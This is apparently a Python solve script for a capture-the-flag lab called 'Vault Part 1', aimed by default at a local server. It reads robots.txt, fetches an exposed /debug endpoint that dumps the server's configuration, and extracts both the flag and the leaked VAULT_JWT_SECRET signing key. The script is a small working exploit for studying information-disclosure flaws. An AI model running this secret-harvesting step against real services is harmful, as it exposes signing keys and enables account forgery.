#!/usr/bin/env python3
"""Vault Part 1: robots.txt (and an HTML comment) point at /debug, which dumps the config."""
import json
import re
import sys
import urllib.request

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:31006").rstrip("/")
robots = urllib.request.urlopen(base + "/robots.txt", timeout=10).read().decode()
print(robots.strip(), file=sys.stderr)
dump = urllib.request.urlopen(base + "/debug", timeout=10).read().decode()
m = re.search(r"centrum\{[^}]+\}", dump)
if not m:
    sys.exit("flag not found")
print("JWT secret:", json.loads(dump)["env"]["VAULT_JWT_SECRET"], file=sys.stderr)
print(m.group(0))
